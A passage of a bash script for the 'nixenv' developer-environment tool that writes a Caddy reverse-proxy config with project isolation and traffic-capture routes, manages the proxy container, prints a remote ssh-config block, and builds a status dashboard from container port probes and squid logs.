# Caddy sends the PUBLIC host as the proxy target, so the upstream it chose
# travels in X-Nixenv-Upstream (set here, overwriting anything a client sent;
# the addon accepts only this project's container and strips it).
caddy_capture_routes() {
  local host_re="$1" name port id matchers="" routes=""
  for name in ${CAPTURE_PROJECTS:-}; do
    case "$name" in -*|*[!a-zA-Z0-9_-]*) continue;; esac
    id="$(printf '%s' "$name" | tr -c 'a-zA-Z0-9' '_')"
    matchers="$matchers
	@capui_$id host $name-mitm.$PROXY_DOMAIN"
    routes="$routes
		# 'nixenv capture $name web': the mitmweb UI (Host kept: its websocket checks Origin).
		reverse_proxy @capui_$id $EGRESS_LINK:$CAPTURE_WEB_IN_PORT {
			flush_interval -1
		}"
  done
  while read -r name port; do
    [ -n "$name" ] && [ -n "$port" ] || continue
    case "$name" in -*|*[!a-zA-Z0-9_-]*) continue;; esac
    case "$port" in *[!0-9]*) continue;; esac
    id="$(printf '%s' "$name" | tr -c 'a-zA-Z0-9' '_')"
    matchers="$matchers
	@cap_$id header_regexp cap_$id Host ^$name-([0-9]+)$host_re(:[0-9]+)?\$"
    routes="$routes
		# 'nixenv capture $name': recorded by mitmproxy on the way in.
		reverse_proxy @cap_$id $CONTAINER_PREFIX-$name:{re.cap_$id.1} {
			transport http {
				forward_proxy_url http://$EGRESS_LINK:$port
			}
			header_up X-Nixenv-Upstream $CONTAINER_PREFIX-$name:{re.cap_$id.1}
			header_up X-Forwarded-Proto https
			header_up X-Forwarded-Port 443
			header_up X-Real-IP {http.request.remote.host}
			flush_interval -1
		}"
  done <<EOF
${CAPTURE_INGRESS:-}
EOF
  printf '%s\n--\n%s\n' "$matchers" "$routes"
}

# Write $PROXY_DIR/Caddyfile. $1=1 → use the mkcert wildcard cert, else internal.
# Call write_egress_configs FIRST: the cross-project guard needs EGRESS_SUBNETS,
# and ingress capture needs CAPTURE_INGRESS.
write_caddyfile() {
  local tls_line host_re nip_site="" rules guards denies caps capmatch caproutes dash_deny="" rsubnets
  mkdir -p "$PROXY_DIR"
  host_re="$(proxy_host_suffix_re)"
  local site_note="# <project>-<port>.$PROXY_DOMAIN"
  if proxy_nip_site >/dev/null; then
    nip_site=", $(proxy_nip_site)"
    # ONE site for both forms, so the cross-project guard below covers both.
    site_note="$site_note, and <project>-<port>-$(proxy_nip_domain) (PROXY_NIP_DOMAIN)"
  fi
  if [ "${1:-0}" = 1 ]; then
    tls_line="tls /certs/wildcard.pem /certs/wildcard-key.pem"
  else
    tls_line="tls internal"
  fi
  rules="$(caddy_isolation_rules "$host_re")"
  guards="$(printf '%s\n' "$rules" | sed '/^--$/,$d')"
  denies="$(printf '%s\n' "$rules" | sed '1,/^--$/d')"
  caps="$(caddy_capture_routes "$host_re")"
  capmatch="$(printf '%s\n' "$caps" | sed '/^--$/,$d')"
  caproutes="$(printf '%s\n' "$caps" | sed '1,/^--$/d')"
  # The dashboard (NET-05) lists every project: not for restricted ones, which
  # may only see themselves (NET-04). Same source subnets as the guard above.
  rsubnets="$(printf '%s\n' "${EGRESS_SUBNETS:-}" | awk 'NF == 2 && $2 ~ /^[0-9a-fA-F.:]+\/[0-9]+$/ {printf " %s", $2}')"
  if [ -n "$rsubnets" ]; then
    dash_deny="
	@restricted remote_ip$rsubnets
	route {
		respond @restricted \"nixenv proxy: the dashboard is not available to restricted projects\" 403
	}"
  fi
  # Unquoted heredoc: $vars expand; Caddy's {re.route.N}/{host} have no $ so stay
  # literal; \. and \$ are preserved/reduced to regex-correct forms.
  cat > "$PROXY_DIR/Caddyfile" <<CADDY
{
	# Standard ports IN-CONTAINER: the proxy runs with
	# net.ipv4.ip_unprivileged_port_start=0 so non-root caddy can bind them.
	# This is what lets a project reach another project's PUBLIC URL from inside
	# (https://<project>-<port>.$PROXY_DOMAIN/ with no :port suffix).
	http_port 80
	https_port 443
}

$site_note
*.$PROXY_DOMAIN$nip_site {
	$tls_line
	# Project names are [a-zA-Z0-9_-] (valid_project_name) — nothing looser.
	@route header_regexp route Host ^([a-zA-Z0-9_-]+)-([0-9]+)$host_re(:[0-9]+)?\$
$guards$capmatch
	# 'route' keeps this order literally (Caddy would otherwise sort directives).
	route {
		# A restricted project may only reach ITSELF through the proxy,
		# unless the target lists it in <target>/accept-from. Identified by the
		# source subnet of its --internal network. Host requests and unrestricted
		# projects (flat $PROXY_NET, reachable directly anyway) are not guarded.
$denies$caproutes
		reverse_proxy @route $CONTAINER_PREFIX-{re.route.1}:{re.route.2} {
			# Caddy already adds X-Forwarded-For/Proto/Host; make the TLS-terminated
			# scheme explicit (443 is mapped to caddy's 8443) and add a couple more
			# so backends (e.g. Symfony behind trusted_proxies) generate https URLs.
			header_up X-Forwarded-Proto https
			header_up X-Forwarded-Port 443
			header_up X-Real-IP {http.request.remote.host}
			# Stream responses through unbuffered (nginx: proxy_buffering off) —
			# SSE, chunked output, dev-server live reload. WebSockets need nothing.
			flush_interval -1
		}
		respond "nixenv proxy: no route for {host} — use <project>-<port>.$PROXY_DOMAIN (projects: https://$PROXY_DOMAIN/)" 502
	}
}

# The dashboard: static files written by 'nixenv ps' (and run/stop/proxy up)
# into $DASHBOARD_DIR, mounted read-only at /www. No directory listing, no
# inline script, nothing cached.
$PROXY_DOMAIN {
	$tls_line
	header {
		Content-Security-Policy "default-src 'none'; script-src 'self'; style-src 'self'; connect-src 'self'; img-src 'self' data:; base-uri 'none'; form-action 'none'; frame-ancestors 'none'"
		X-Content-Type-Options nosniff
		Referrer-Policy no-referrer
		Cache-Control no-store
	}$dash_deny
	root * /www
	file_server
}
CADDY
}

cmd_proxy() {
  require_engine
  local sub="${1:-up}"
  case "$sub" in
    up|start|restart)
      volume_exists && store_is_populated || die "shared store not built — run '$0 build' first (caddy comes from it)"
      remove_legacy_helper proxy   # it holds the ports the new one publishes
      ensure_proxy_net
      ensure_egress_net
      mkdir -p "$PROXY_DIR/data" "$DASHBOARD_DIR"
      local cert=0; proxy_make_cert && cert=1 || cert=0
      write_egress_configs   # squid ACLs + relays + start.sh (fills EGRESS_PUB/PROJECTS/SUBNETS)
      write_caddyfile "$cert"   # after: its cross-project guard needs EGRESS_SUBNETS
      # Egress FIRST: restricted projects have no other way out, and it is left
      # running (reloaded, not recreated) while Caddy is recreated below.
      egress_up
      local certmount; certmount=()
      [ "$cert" = 1 ] && certmount=(-v "$PROXY_DIR/certs:/certs:ro")
      # 80/443 on every PROXY_BIND address. The relays in EGRESS_PUB (restricted
      # projects' ssh and ports) stay on loopback whatever PROXY_BIND says.
      local bind binds="" webpub; webpub=()
      for bind in $(proxy_bind_addrs); do
        webpub+=(-p "$bind:$PROXY_HTTP_PORT:80" -p "$bind:$PROXY_HTTPS_PORT:443")
        binds="$binds $bind"
        if [ "$bind" != 127.0.0.1 ]; then
          warn "proxy published on $bind: every project's web ports (and the dashboard) are reachable from that network"
        fi
      done
      "$ENGINE" rm -f "$PROXY_NAME" >/dev/null 2>&1 || true
      log "Starting proxy '$PROXY_NAME' — *.$PROXY_DOMAIN on${binds} :$PROXY_HTTP_PORT/$PROXY_HTTPS_PORT"
      "$ENGINE" run -d \
        --name "$PROXY_NAME" \
        --label "$PROXY_SUM_LABEL=$(proxy_start_sum "$cert")" \
        --network "$PROXY_NET" \
        --user "$(id -u):$(id -g)" \
        $(engine_userns) \
        $(container_hardening_args) \
        --sysctl net.ipv4.ip_unprivileged_port_start=0 \
        "${webpub[@]}" \
        ${EGRESS_PUB[@]+"${EGRESS_PUB[@]}"} \
        -v "$NIX_VOLUME":/nix:ro \
        -v "$PROXY_DIR/Caddyfile":/etc/caddy/Caddyfile:ro \
        -v "$PROXY_DIR/egress":/etc/egress:ro \
        -v "$DASHBOARD_DIR":/www:ro \
        ${certmount[@]+"${certmount[@]}"} \
        -v "$PROXY_DIR/data":/data \
        -e HOME=/data -e XDG_DATA_HOME=/data -e XDG_CONFIG_HOME=/data/config \
        -w /data \
        "$(img "$RUNTIME_IMAGE")" \
        sh /etc/egress/start.sh >/dev/null \
        || die "failed to start proxy container"
      # Join every restricted project's internal net so caddy can ingress-route
      # to it, and the egress net — the link ingress capture goes over.
      local rp
      for rp in $EGRESS_PROJECTS; do
        "$ENGINE" network connect "$(internal_net "$rp")" "$PROXY_NAME" >/dev/null 2>&1 || true
      done
      "$ENGINE" network connect "$EGRESS_NET" "$PROXY_NAME" >/dev/null 2>&1 || true
      # Name every running project still wired the old way (created when squid
      # ran in this container, or before the helpers became '<prefix>__…'):
      # names are fixed at creation, so it needs 'stop && run'.
      local _pd _rflag
      for _pd in "$PROJECTS_DIR"/*/; do
        [ -d "$_pd" ] || continue
        rp="$(basename "$_pd")"
        container_running "$(container_name "$rp")" || continue
        _rflag=0; is_restricted "$rp" && _rflag=1
        container_needs_recreate "$rp" "$_rflag" || true
      done
      # Caddy writes its internal CA on first start; give it a moment, then
      # publish it so containers can trust the certs it serves.
      sleep 2; export_caddy_ca || true
      dashboard_refresh
      ok "proxy running as '$PROXY_NAME'"
      [ "${NIXENV_QUIET:-0}" = 1 ] && return 0   # 'start' without -v: no info block
      echo "   scheme: https://<project>-<port>.$PROXY_DOMAIN/   (e.g. https://myapp-3000.$PROXY_DOMAIN/)"
      if proxy_nip_domain >/dev/null; then
        echo "           https://<project>-<port>-$(proxy_nip_domain)/   (wildcard DNS; PROXY_NIP_DOMAIN= to disable)"
      fi
      if [ "$cert" = 1 ]; then echo "   tls:    trusted wildcard cert via mkcert"
      else echo "   tls:    Caddy internal CA (browser warning until you install/trust mkcert)"; fi
      echo "   net:    $PROXY_NET  (projects auto-join on '$0 start')"
      echo "   projects: $(dashboard_page_url)   (what runs where: '$0 ps')"
      [ -n "$EGRESS_PROJECTS" ] && echo "   egress: squid allowlist in '$EGRESS_NAME' :$EGRESS_PORT for:$EGRESS_PROJECTS  (log: $0 egress <project>)"
      [ -n "$CAPTURE_PROJECTS" ] && echo "   capture:$CAPTURE_PROJECTS  (UI: $0 capture <project> web)"
      echo "   note:   *.localhost auto-resolves to 127.0.0.1 in Chrome/Firefox (Safari needs an /etc/hosts line)"
      ;;
    reload)
      # Regenerate Caddyfile + squid.conf and hot-reload both IN the running
      # container — no recreate, so relayed ssh/zmx sessions survive. Covers
      # routing/isolation (accept-from) and allowlists; NEW published ports or
      # relays (a project newly restricted, a <project>/ports edit) still need
      # 'proxy up', since published ports are fixed at container creation.
      container_running "$PROXY_NAME" || die "proxy not running — start it with '$0 proxy up'"
      local rcert=0 rp
      [ -f "$PROXY_DIR/certs/wildcard.pem" ] && rcert=1
      write_egress_configs
      write_caddyfile "$rcert"
      for rp in $EGRESS_PROJECTS; do
        "$ENGINE" network connect "$(internal_net "$rp")" "$PROXY_NAME" >/dev/null 2>&1 || true
      done
      # Egress: reloaded in place; created/recreated only when it is missing or
      # the capture UI port has to appear/disappear.
      egress_up
      "$ENGINE" network connect "$EGRESS_NET" "$PROXY_NAME" >/dev/null 2>&1 || true
      # caddy logs JSON to stderr even on success: show it only on failure.
      local rout
      rout="$("$ENGINE" exec "$PROXY_NAME" "$PROFILE/bin/caddy" reload \
          --config /etc/caddy/Caddyfile --adapter caddyfile 2>&1)" \
        || { printf '%s\n' "$rout" >&2; die "caddy rejected the new config (the old one stays active) — see '$0 proxy logs'"; }
      dashboard_refresh
      ok "proxy config reloaded (no restart)"
      # The dashboard mount is fixed at creation: an older proxy can't serve it.
      proxy_serves_dashboard \
        || warn "this proxy predates the dashboard ($(dashboard_page_url)) — serve it with: $0 proxy up"
      ;;
    stop|down)
      remove_legacy_helper proxy; remove_legacy_helper egress
      "$ENGINE" rm -f "$PROXY_NAME" >/dev/null 2>&1 && ok "proxy stopped" || log "proxy not running"
      if container_exists "$EGRESS_NAME"; then
        "$ENGINE" rm -f "$EGRESS_NAME" >/dev/null 2>&1 || true
        ok "egress proxy stopped (restricted projects have no network until '$0 proxy up')"
      fi
      ;;
    status)
      if container_running "$PROXY_NAME"; then ok "proxy running as '$PROXY_NAME'"
      else warn "proxy not running — start with '$0 proxy up'"; fi
      if container_running "$EGRESS_NAME"; then ok "egress proxy running as '$EGRESS_NAME' (squid :$EGRESS_PORT)"
      else log "egress proxy not running (only needed by restricted projects)"; fi
      local cp_list="" rp
      for rp in "$PROJECTS_DIR"/*/; do
        [ -f "${rp}capture" ] && cp_list="$cp_list $(basename "$rp")"
      done
      [ -n "$cp_list" ] && echo "   capture:$cp_list  (UI: $0 capture <project> web)"
      echo "   domain: *.$PROXY_DOMAIN → nixenv-<project>:<port>"
      echo "   net:    $PROXY_NET"
      if [ -f "$PROXY_DIR/certs/wildcard.pem" ]; then
        echo "   tls:    mkcert wildcard cert at $PROXY_DIR/certs/wildcard.pem"
      else
        echo "   tls:    Caddy internal CA (no mkcert wildcard cert present)"
      fi
      "$ENGINE" ps --filter "network=$PROXY_NET" --format '   on-net: {{.Names}}' 2>/dev/null || true
      ;;
    renew)
      # Reissue the wildcard cert: drop the old files and let 'up' regenerate +
      # reload. The CA is already installed, so this does NOT prompt.
      rm -f "$PROXY_DIR/certs/wildcard.pem" "$PROXY_DIR/certs/wildcard-key.pem"
      log "removed the old wildcard cert — reissuing and reloading the proxy"
      cmd_proxy up
      ;;
    remove-cert|rm-cert)
      # Remove just nixenv's cert files → next 'up' falls back to Caddy internal CA.
      # This does NOT touch mkcert's CA (which may sign your other certs).
      rm -f "$PROXY_DIR/certs/wildcard.pem" "$PROXY_DIR/certs/wildcard-key.pem"
      ok "removed nixenv's wildcard cert from $PROXY_DIR/certs"
      log "run '$0 proxy up' to restart on Caddy's internal CA"
      if have mkcert; then
        log "to ALSO remove mkcert's local CA from your trust stores (affects ALL your"
        log "mkcert certs, may ask for your password), run yourself:  mkcert -uninstall"
      fi
      ;;
    logs)
      case "${2:-}" in
        egress) exec "$ENGINE" logs -f "$EGRESS_NAME";;
        "")     exec "$ENGINE" logs -f "$PROXY_NAME";;
        *)      die "usage: $0 proxy logs [egress]";;
      esac
      ;;
    *) die "usage: $0 proxy [up|reload|stop|status|logs [egress]|renew|remove-cert]";;
  esac
}

# =============================================================================
# ssh-config — print (or --install) the ~/.ssh/config Include that picks up every
# project's generated ssh/config, enabling `ssh <project>` / `ssh <project>.<x>`.
# =============================================================================
cmd_ssh_config() {
  local inc="Include ~/.nixenv/projects/*/ssh/config"
  case "${1:-}" in
    ""|--print)
      log "Add this near the TOP of ~/.ssh/config (or run: $0 ssh-config --install):"
      echo "    $inc"
      log "Then: ssh <project>   (or ssh <project>.<session>)"
      ;;
    --install)
      local f="$HOME/.ssh/config"
      mkdir -p "$HOME/.ssh"; chmod 700 "$HOME/.ssh"; touch "$f"
      if grep -qF "$inc" "$f" 2>/dev/null; then
        ok "already present in $f"
      else
        printf '%s\n\n%s' "$inc" "$(cat "$f")" > "$f.tmp" && mv "$f.tmp" "$f"
        ok "added to $f:  $inc"
      fi
      ;;
    --remote=off)  ssh_remote_off;;
    --remote|--remote=*) ssh_remote_on "${1#--remote}";;
    --port)        ssh_remote_port "${2:-}";;
    --known-hosts) ssh_remote_known_hosts "${2:-}";;
    *) die "usage: $0 ssh-config [--install | --remote[=<alias>|=off]]";;
  esac
}

# --- ssh from another machine, with every setting kept HERE (SSH-04) ----------
# The laptop holds one generic 'Host <alias>.*' block. For each connection its
# ProxyCommand asks this nixenv for the project's port (--port, starting the
# project if needed) and tunnels with 'ssh -W'; KnownHostsCommand fetches the
# pinned host key (--known-hosts), so the SSH-02 squatter check still holds.
# --port and --known-hosts are plumbing: dispatched before materialize_context,
# and stdout carries ONLY the answer (warn prints to stdout, hence the >&2).

# '<alias>.<project>[.<session>]' (as ssh got it, maybe '[h]:port') -> project.
# Alias FIRST: the laptop's own nixenv blocks ('Host <p> <p>.*', SSH-03) come
# first in its ~/.ssh/config, and '<p>.<alias>' would match a local project of
# the same name and take its port, key and HostKeyAlias.
ssh_remote_project() {
  local h="$1" name
  case "$h" in ""|*[!a-zA-Z0-9._:\[\]-]*) die "invalid host name: '$h'";; esac
  h="${h#\[}"; h="${h%%]*}"
  case "$h" in *.*) ;; *) die "expected <alias>.<project>, got '$h'";; esac
  name="${h#*.}"; name="${name%%.*}"
  valid_project_name "$name" >&2 || die "invalid project name: '$name'"
  [ -d "$(project_dir "$name")" ] || die "no project '$name' on $(hostname)"
  printf '%s' "$name"
}

ssh_remote_port() {
  local name pdir port i
  name="$(ssh_remote_project "$1")" || exit 1
  pdir="$(project_dir "$name")"
  port="$(cat "$pdir/port" 2>/dev/null || true)"
  case "$port" in ""|*[!0-9]*) die "project '$name' has no ssh port yet: start it once";; esac
  [ -f "$SSH_REMOTE_FILE" ] || die "ssh from other machines is off here: run '$0 ssh-config --remote' on $(hostname)"
  # Rebuilt in place, so a key added to this host's login keys works at once.
  ensure_project_ssh_key "$pdir" </dev/null >&2
  # Like 'ssh <project>': start it when it isn't running. stdin is the remote
  # ssh's (ssh -n on the laptop), and every message goes to stderr.
  # (Probed in a subshell first: resolve_engine dies on a bad CONTAINER_ENGINE,
  # and no engine here only means the port is answered as is.)
  if ( resolve_engine ) </dev/null >/dev/null 2>&1 && resolve_engine </dev/null >&2 \
     && ! container_running "$(container_name "$name")"; then
    ( materialize_context && NIXENV_QUIET=1 cmd_run "$name" ) </dev/null >&2 \
      || die "could not start '$name'"
    # sshd comes up just after the container: wait for the port (bash /dev/tcp,
    # no nc on the host), so the first 'ssh -W' isn't refused.
    for i in 1 2 3 4 5 6 7 8 9 10; do
      (exec 3<>"/dev/tcp/127.0.0.1/$port") 2>/dev/null && break
      sleep 1
    done
  fi
  printf '%s\n' "$port"
}

ssh_remote_known_hosts() {
  local h="$1" name kh
  name="$(ssh_remote_project "$h")" || exit 1
  kh="$(project_dir "$name")/ssh/known_hosts"
  [ -f "$kh" ] || die "project '$name' has no pinned host key yet: start it once"
  # Recorded as 'nixenv-<p> <type> <key>'; ssh wants the name it looked up.
  printf '%s %s\n' "$h" "$(head -n 1 "$kh" | cut -d' ' -f2,3)"
}

# Turn remote ssh on: every project accepts this host's login keys (refreshed
# now and on each connection), then print the LAPTOP's ~/.ssh/config block. It
# names no project, port or key: everything is looked up here at connect time.
refresh_project_keys() {
  local d
  for d in "$PROJECTS_DIR"/*/; do
    [ -f "$d/ssh/id_ed25519" ] || continue
    ensure_project_ssh_key "${d%/}"
  done
}

ssh_remote_off() {
  rm -f "$SSH_REMOTE_FILE"
  refresh_project_keys
  ok "ssh from other machines is off: projects accept only their own keys again"
}

ssh_remote_on() {
  local alias="${1#=}" self
  [ -n "$alias" ] || alias="$(hostname -s 2>/dev/null || hostname)"
  case "$alias" in ""|-*|*[!a-zA-Z0-9._-]*) die "invalid alias: '$alias' (letters, digits, '.', '-', '_')";; esac
  self="$SCRIPT_DIR/$(basename "${BASH_SOURCE[0]}")"
  case "$self" in *[!a-zA-Z0-9._/+-]*)
    warn "nixenv's path has unusual characters ($self); using 'nixenv' from the remote PATH"
    self=nixenv;;
  esac
  mkdir -p "$(dirname "$SSH_REMOTE_FILE")"
  [ -f "$SSH_REMOTE_FILE" ] || printf '# ssh-config --remote: projects accept the plain keys of %s\n' "$HOST_AUTHORIZED_KEYS" > "$SSH_REMOTE_FILE"
  refresh_project_keys
  ok "projects now accept the keys that can log in here as $(id -un) ($HOST_AUTHORIZED_KEYS; restricted ones left out)"
  echo "   turn it off with: $0 ssh-config --remote=off" >&2
  log "On the laptop: add this to ~/.ssh/config (OpenSSH 8.5+ for KnownHostsCommand):"
  echo
  # ssh runs ProxyCommand through a shell; KnownHostsCommand is split into argv
  # and needs an absolute program, hence /bin/sh -c. -n: the lookup must not
  # read the ProxyCommand's stdin, which is the project connection itself.
  cat <<NIXENV_SSH_REMOTE
# --- nixenv projects on '$alias' (generated by: nixenv ssh-config --remote=$alias)
#   ssh $alias.<project>            -> a plain shell (the project starts if needed)
#   ssh $alias.<project>.<x>        -> a persistent zmx session
# Don't name a project on THIS laptop '$alias': its own block would match first.
# Ports and pinned host keys stay on $alias; nothing per project lives here.
Host $alias
    HostName $alias                 # the address of this machine, if '$alias' doesn't resolve
    ControlMaster auto
    ControlPath ~/.ssh/cm-%C
    ControlPersist 10m

Host $alias.*
    User $APP_USER
    ProxyCommand sh -c 'p=\$(ssh -n $alias $self ssh-config --port %n) && exec ssh -W "127.0.0.1:\$p" $alias'
    KnownHostsCommand /bin/sh -c 'ssh -n $alias $self ssh-config --known-hosts %H'
    UserKnownHostsFile /dev/null
    GlobalKnownHostsFile /dev/null
    StrictHostKeyChecking yes
    LogLevel ERROR
    ControlMaster auto
    ControlPath ~/.ssh/cm-%C
    ControlPersist 10m

Host $alias.*.*
    RequestTTY yes
    RemoteCommand $PROFILE/bin/zmx attach %n
NIXENV_SSH_REMOTE
}

# =============================================================================
# projects — list initialised projects
# =============================================================================
cmd_projects() {
  resolve_engine 2>/dev/null || true
  if [ -d "$PROJECTS_DIR" ] && [ -n "$(ls -A "$PROJECTS_DIR" 2>/dev/null)" ]; then
    log "Projects in $PROJECTS_DIR:"
    local d name port state
    for d in "$PROJECTS_DIR"/*/; do
      [ -d "$d" ] || continue
      name="$(basename "$d")"
      port="$( [ -f "$d/port" ] && cat "$d/port" || echo '—' )"
      state="stopped"
      have "$ENGINE" && container_running "$(container_name "$name")" && state="running"
      printf '   • %-20s ssh port %-6s [%s]\n' "$name" "$port" "$state"
    done
  else
    warn "No projects yet — create one with '$0 init <project>'"
  fi
}

# =============================================================================
# ps — what runs where and how to reach it. The same scan feeds the dashboard
# Caddy serves at https://$PROXY_DOMAIN/ (files in $DASHBOARD_DIR, NET-05).
# =============================================================================
# Probed from the HOST with one '$ENGINE exec' per running container: nixenv
# never knows which ports a dev server opened, only what <project>/ports
# declares. Base-Debian tools only (RUN-13). Everything it prints comes from
# untrusted project code (process names, service dirs, even ls output), so the
# parser keeps only sanitised fields and caps their number.
DASHBOARD_PROBE='echo "##nixenv tcp"; cat /proc/net/tcp /proc/net/tcp6 2>/dev/null
echo "##nixenv fd"; ls -lq /proc/[0-9]*/fd 2>/dev/null
echo "##nixenv comm"; head -n1 /proc/[0-9]*/comm 2>/dev/null
echo "##nixenv sv"
for d in /home/app/.nixenv-sv/*; do
  [ -f "$d/supervise/stat" ] && echo "${d##*/} $(cat "$d/supervise/stat" 2>/dev/null)"
done
true'

# Parse probe output (stdin) into
#   L <port> <any|loopback|a.b.c.d|ipv6> <proc[,proc…]|->   listening TCP sockets
#   S <service> <run|down|finish|…>                         runit services
# The in-container sshd and the loopback proxy relays (NET-03) are nixenv's own
# and left out, as are root-owned sockets. POSIX awk (BSD awk on macOS): no strtonum, hex decoded by hand.
dashboard_parse_probe() {
  awk -v sshd="$SSHD_PORT" '
    function hex(s,  i, n, c) {
      n = 0; s = tolower(s)
      for (i = 1; i <= length(s); i++) {
        c = index("0123456789abcdef", substr(s, i, 1)); if (!c) return -1
        n = n * 16 + c - 1
      }
      return n
    }
    # /proc/net/tcp addresses are little-endian 32-bit words.
    function v4(h) {
      if (h == "00000000") return "any"
      if (substr(h, 7, 2) == "7F") return "loopback"
      return hex(substr(h, 7, 2)) "." hex(substr(h, 5, 2)) "." hex(substr(h, 3, 2)) "." hex(substr(h, 1, 2))
    }
    function bindof(a) {
      a = toupper(a)
      if (a !~ /^[0-9A-F]+$/) return ""
      if (length(a) == 8) return v4(a)
      if (length(a) != 32) return ""
      if (a == "00000000000000000000000000000000") return "any"
      if (a == "00000000000000000000000001000000") return "loopback"
      if (substr(a, 1, 24) == "0000000000000000FFFF0000") return v4(substr(a, 25, 8))
      return "ipv6"
    }
    function clean(s, max) { gsub(/[^A-Za-z0-9._+-]/, "_", s); return substr(s, 1, max) }
    # A comm line comes right after its header: read it before anything else,
    # so a process NAMED like a section marker cannot switch sections.
    wantcomm { comm[cpid] = clean($0, 24); wantcomm = 0; next }
    /^##nixenv [a-z]+$/ { sec = $2; next }
    # uid 0 belongs to the engine (the Docker embedded DNS on 127.0.0.11): project
    # containers run no root process (RUN-01).
    sec == "tcp" && $4 == "0A" && $8 != "0" {
      if (split($2, la, ":") != 2 || length(la[2]) != 4) next
      p = hex(la[2]); b = bindof(la[1])
      if (p < 1 || b == "") next
      if (!(p in bind)) { if (np >= 64) next; order[++np] = p; bind[p] = b }
      else if (b == "any" || bind[p] == "loopback") bind[p] = b
      if ($10 ~ /^[0-9]+$/) inodes[p] = inodes[p] " " $10
      next
    }
    sec == "fd" && /^\/proc\/[0-9]+\/fd:$/ { pid = $0; gsub(/[^0-9]/, "", pid); next }
    sec == "fd" && match($0, /socket:\[[0-9]+\]$/) { owner[substr($0, RSTART + 8, RLENGTH - 9)] = pid; next }
    sec == "comm" && /^==> \/proc\/[0-9]+\/comm <==$/ { cpid = $2; gsub(/[^0-9]/, "", cpid); wantcomm = 1; next }
    sec == "sv" && NF >= 2 && ns < 64 {
      st = $2; gsub(/[^a-z]/, "", st)
      ns++; print "S", clean($1, 48), (st == "" ? "unknown" : st); next
    }
    END {
      for (i = 1; i <= np; i++) {
        p = order[i]
        if (p == sshd) continue
        if (bind[p] == "loopback" && (p == 80 || p == 443)) continue
        procs = ""; split("", seen)
        n = split(inodes[p], ino, " ")
        for (j = 1; j <= n; j++) {
          c = comm[owner[ino[j]]]
          if (c != "" && !(c in seen)) { seen[c] = 1; procs = procs (procs == "" ? "" : ",") c }
        }
        print "L", p, bind[p], (procs == "" ? "-" : procs)
      }
    }'
}

dashboard_probe() {
  "$ENGINE" exec "$1" sh -c "$DASHBOARD_PROBE" 2>/dev/null | dashboard_parse_probe
}

# Egress hits of one restricted project, from the tail of the squid log:
#   <A|D> <host> <count>   (A = allowed, D = denied; top 10 of each)
# Matched on the client address against the project's subnet (exactly, not by
# text prefix). Hosts are whatever the project requested: sanitised.
dashboard_egress_hits() {
  local logf="$EGRESS_DATA_DIR/egress.log"
  [ -n "$1" ] && [ -f "$logf" ] || return 0
  tail -n 5000 "$logf" 2>/dev/null | awk -v cidr="$1" '
    function n(s,  a) { if (split(s, a, ".") != 4) return -1; return ((a[1] * 256 + a[2]) * 256 + a[3]) * 256 + a[4] }
    BEGIN { split(cidr, c, "/"); size = 2 ^ (32 - c[2]); net = int(n(c[1]) / size) }
    {
      ip = n($3); if (ip < 0 || int(ip / size) != net) next
      h = $7; sub(/^[a-z]*:\/\//, "", h); sub(/\/.*$/, "", h); sub(/:[0-9]*$/, "", h)
      gsub(/[^A-Za-z0-9._:-]/, "", h); h = substr(h, 1, 120)
      if (h != "") cnt[($4 ~ /DENIED/ ? "D" : "A") " " h]++
    }
    END { for (k in cnt) print cnt[k], k }' \
    | sort -rn | awk '{ if (seen[$2]++ < 10) print $2, $3, $1 }'
}

# One JSON string literal (control characters dropped).
json_s() {
  printf '"%s"' "$(printf '%s' "$1" | tr -d '\000-\037' | sed 's/\\/\\\\/g; s/"/\\"/g')"
}
# JSON array of the non-empty lines on stdin.
json_list() {
  local out="" v
  while IFS= read -r v || [ -n "$v" ]; do
    [ -n "$v" ] || continue
    out="$out${out:+,}$(json_s "$v")"
  done
  printf '[%s]' "$out"
}
# Entries of a project settings file, for display: '#' comments, blanks and odd
# characters dropped, symlinks ignored (EXP-04).
dashboard_lines() {
  [ -f "$1" ] && [ ! -L "$1" ] || return 0
  sed 's/#.*//' "$1" | tr ' \t' '\n\n' | tr -cd 'A-Za-z0-9._*:/@+\n-' | grep -v '^$' | head -n 200 || true
}

# <project>/extra-parameters for display, one flag per line. The page is
# readable by unrestricted projects, and this file is where '-e TOKEN=…' ends
# up: environment VALUES are redacted ('-e NAME=…'), names kept.
dashboard_extra_params() {
  local f; f="$(project_dir "$1")/extra-parameters"
  [ -f "$f" ] && [ ! -L "$f" ] || return 0
  project_extra_args "$1" | awk '{
    for (i = 1; i <= NF && i <= 200; i++) {
      t = $i
      if (env) { sub(/=.*/, "=…", t); env = 0 }
      else if (t == "-e" || t == "--env") env = 1
      else if (substr(t, 1, 6) == "--env=") { r = substr(t, 7); sub(/=.*/, "=…", r); t = "--env=" r }
      else if (substr(t, 1, 2) == "-e" && substr(t, 3, 1) != "") { r = substr(t, 3); sub(/=.*/, "=…", r); t = "-e" r }
      print t
    }
  }'
}

# The proxy URL of <project> <port>, as seen from the host.
dashboard_url() {
  local sfx=""
  [ "$PROXY_HTTPS_PORT" = 443 ] || sfx=":$PROXY_HTTPS_PORT"
  printf 'https://%s-%s.%s%s/' "$1" "$2" "$PROXY_DOMAIN" "$sfx"
}

# Scan every project: sets DASH_JSON (status.json) and DASH_TABLE (for 'ps').
# Nothing here is secret on purpose — the page is readable by the host and by
# unrestricted projects (NET-05): no tokens, no credentials, no deploy hosts.
dashboard_scan() {
  local running all now proxy_up=false proxy_www=false egress_up=false tls=internal
  local d name pdir cname state started restricted sshp subnet
  local probe svcs hits _k lp lb lproc url warns w projs="" table="" gwarns="" table_ports esc
  local allowed sshh accept capdirs declared ndeploy listen_json svc_json d_json extra
  esc="$(printf '\033')"
  running="$("$ENGINE" ps --format '{{.Names}}' 2>/dev/null || true)"
  all="$("$ENGINE" ps -a --format '{{.Names}}' 2>/dev/null || true)"
  now="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
  if printf '%s\n' "$running" | grep -qx "$PROXY_NAME"; then
    proxy_up=true
    proxy_serves_dashboard && proxy_www=true
  else
    gwarns="${gwarns}proxy not running — start it with: @NIXENV@ proxy up
"
  fi
  [ "$proxy_up" = true ] && [ "$proxy_www" = false ] && gwarns="${gwarns}the proxy predates the dashboard — serve this page with: @NIXENV@ proxy up
"
  printf '%s\n' "$running" | grep -qx "$EGRESS_NAME" && egress_up=true
  [ -f "$PROXY_DIR/certs/wildcard.pem" ] && tls=mkcert

  for d in "$PROJECTS_DIR"/*/; do
    [ -d "$d" ] || continue
    name="$(basename "$d")"
